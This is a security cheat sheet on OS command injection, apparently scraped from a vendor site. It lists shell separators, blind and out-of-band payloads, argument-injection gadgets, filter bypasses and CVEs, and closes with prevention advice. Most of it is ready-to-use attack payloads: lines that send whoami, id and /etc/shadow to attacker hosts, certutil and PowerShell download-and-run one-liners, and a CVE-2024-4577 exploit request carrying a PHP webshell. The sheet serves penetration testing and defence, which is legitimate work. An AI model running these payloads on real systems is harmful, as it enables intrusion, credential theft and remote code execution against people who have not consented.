# Vulnsy - OS Command Injection Cheat Sheet
Source: https://www.vulnsy.com/cheat-sheets/command-injection
Scraped: 2026-11-29 | CWE-77/78/88, OWASP A03

## Detection signals
- Output reflection: stdout (uid=0(root)...) in response.
- Error reflection: `/bin/sh: 1: ...` (Unix) / `'foo' is not recognized...` (Windows) leaks.
- Differential: `&& true` vs `&& false ||` return different bodies -> confirms shell evaluation.

## Separators
`; id` (Unix sh; NOT Windows cmd), `| id` (both), `& id` (Unix bg / Windows sequential), `&& id` (on success), `|| id` (on failure), `` `id` `` (Unix, inside double quotes), `$(id)` (POSIX, survives backtick blocklists, both quote contexts), `%0a id` (URL-encoded LF via CGI; `%0d` sometimes Windows), `'; id; '` (break single quote + reopen), `| id #` (# comments the rest).

## Blind detection
- Latency >= injected sleep N (baseline N=0).
- Collaborator/Interactsh DNS or HTTP hit from target IP.
- File-write reflection: `;id > /var/www/static/x.txt` then GET /static/x.txt.
Payloads: `; sleep 10`; `& ping -c 10 127.0.0.1 &` (sleep filtered); Windows `&& ping -n 11 127.0.0.1` / `| timeout 10`; `$(sleep 10)`; `; perl -e 'sleep 10';` (universal fallback).
OOB: `; nslookup $(whoami).c.attacker.example`; `| nslookup \`id|base64\`.c.attacker.example` (base64 keeps labels valid); `; curl http://attacker/?d=$(id|base64 -w0)` (HTTP high-throughput); Windows `& powershell -c "Resolve-DnsName $(whoami).c.attacker"`.

## OS fingerprint
`is not recognized...` -> Windows cmd; `/bin/sh: 1:` -> Unix. `%COMSPEC%`/`%USERNAME%` -> Windows; `$HOME`/`$USER` -> Unix. `; echo ${BASH_VERSION:0:1}` -> 4/5 = bash, empty = sh/dash.

## Windows-specific
`& whoami`; `& certutil -urlcache -split -f http://a/x.exe x.exe & x.exe` (LOLBAS downloader); `& curl http://a/x.exe -o x.exe & x.exe`; `%COMSPEC% /c whoami` (cmd filtered); `; powershell -enc <b64-utf16le>`; `| iex(New-Object Net.WebClient).DownloadString('http://a/x')` (fileless).

## Argument injection gadgets (value begins with `-`/`--`; fix = list-form + `--`)
- curl: `--output /tmp/sh -d @/etc/shadow http://attacker/` (exfil file + drop payload). `-K <url>` load config.
- ssh: `-oProxyCommand=id victim` (runs id locally; victim need not resolve).
- git: `clone --upload-pack="id" attacker:repo.git` (also core.fsmonitor/core.gitProxy; CI/CD webhooks).
- tar: `--checkpoint=1 --checkpoint-action=exec=sh attacker.tar`.
- find: `. -exec /bin/sh \; -quit` (SUID privesc, GTFOBins).
- wget: `--use-askpass=/path/to/evil http://attacker/`.
- zip: `-T -TT 'sh #' /tmp/x.zip /etc/passwd`.
- mvn: `-Dexec.executable=/bin/sh -Dexec.args='-c id' exec:exec`.
- Filename-as-flag: an uploaded filename `--checkpoint-action=exec=sh` passed to tar/convert/ffmpeg/unzip = RCE with NO separators (reachable via file-upload UI).

## Char-restricted bypasses
`cat${IFS}/etc/passwd`; `cat${IFS}$9/etc/passwd` ($9 empty positional, separates token); `{cat,/etc/passwd}`; `cat</etc/passwd`; `X=$'\x20';cat${X}/etc/passwd`; `/???/?s` (=/bin/ls); `/???/??t /???/p??sw?` (=cat /etc/passwd); `w'h'o'am'i`; `bash<<<$(base64 -d<<<"aWQ=")`; `BASH_ENV=/dev/stdin bash <<<id` (bash -c + attacker env var, no separators - Shellshock-class).

## CVE-2024-4577 (PHP-CGI on Windows best-fit argument injection)
Soft-hyphen U+00AD (`%AD`) best-fit-mapped to `-` by Windows MBCS -> revives CVE-2012-1823. `POST /index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input` + body `<?php system($_GET['c']); ?>`. watchTowr variant adds `%ADn` (disable php.ini). Mass-exploited Q1 2025. Applies to .php via CGI on Windows, PHP < 8.1.29/8.2.20/8.3.8.

## Prevention (per-language, list-form / shell=False)
- Don't shell out - language-native APIs (os.makedirs, requests, libvips/Pillow not ImageMagick).
- Python: `subprocess.run(["nmap","-sT",target], shell=False, check=True)` - NEVER shell=True / os.system / os.popen with interpolation.
- Node: `execFile('ping',['-c','1',host])` - NEVER exec() with interpolation.
- Java: `ProcessBuilder("ping","-c","1",host)` or `Runtime.exec(String[])` - NEVER exec(String).
- Go: `exec.Command("ping","-c","1",host)` - NEVER `exec.Command("sh","-c",...)`.
- PHP: `proc_open(['ping','-c','1',$host],...)` array form (7.4+), or escapeshellarg (NOT escapeshellcmd).
- `--` end-of-options sentinel before user positional args: `git clone -- "$URL"`, `curl -- "$URL"`, `rm -- "$FILE"`.
- Allowlist values (numeric ^\d+$, hostname RFC-1123 regex, IP via lib type); drop privileges (seccomp/AppArmor); log every exec.
- Post-injection privesc: GTFOBins (find -exec, tar --checkpoint-action, awk BEGIN system, vim :!sh, less !sh, env) / LOLBAS (Windows).

## Real-world CVEs (2024 wave)
CVE-2024-4577 (PHP-CGI Windows best-fit, mass-exploited), CVE-2024-3400 (Palo Alto GlobalProtect pre-auth, nation-state KEV), CVE-2024-23897 (Jenkins CLI args4j expandAtFiles argument injection, KEV), CVE-2024-21887 (Ivanti Connect Secure, chained with CVE-2023-46805 auth bypass), CVE-2024-20399 (Cisco NX-OS CLI), CVE-2024-3721 (TBK DVR, weaponized by Mirai), FG-IR-24-344 (Fortinet FortiOS CLI). Pattern: network-device web/CLI boundary passing user strings into device CLI unescaped.
